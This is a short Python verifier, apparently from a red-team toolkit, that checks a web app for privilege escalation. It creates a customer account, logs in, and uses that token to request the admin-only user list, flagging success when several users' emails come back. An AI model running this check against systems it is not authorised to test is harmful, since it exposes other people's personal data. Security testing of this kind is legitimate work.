import secrets

from redteam.transport.client import TransportClient


def verify_privilege_escalation(base_url: str, run_id: str = "RUN-2026-001") -> dict:
    """
    Confirms privilege escalation only when a low-privilege (customer) token
    can access an admin-only resource and genuinely receives other users'
    data — not a 401/403, and not an empty/self-only response.
    """
    client = TransportClient(run_id)
    suffix = secrets.token_hex(4)
    email = f"privesc_{suffix}@example.com"
    password = "Password123!"

    client.request(
        "POST", f"{base_url}/api/Users",
        json={"email": email, "password": password, "role": "customer"},
    )
    login = client.request(
        "POST", f"{base_url}/rest/user/login",
        json={"email": email, "password": password},
    )
    low_priv_token = login.json()["authentication"]["token"]

    # The attack: low-priv customer token requesting the admin-only user list
    resp = client.request(
        "GET", f"{base_url}/api/Users/",
        headers={"Authorization": f"Bearer {low_priv_token}"},
    )

    body = resp.text
    confirmed = (
        resp.status_code == 200
        and '"data"' in body
        and body.count('"email"') > 1  # more than just our own account
    )

    client.close()
    return {
        "confirmed": confirmed,
        "status_code": resp.status_code,
        "body_preview": body[:300],
    }
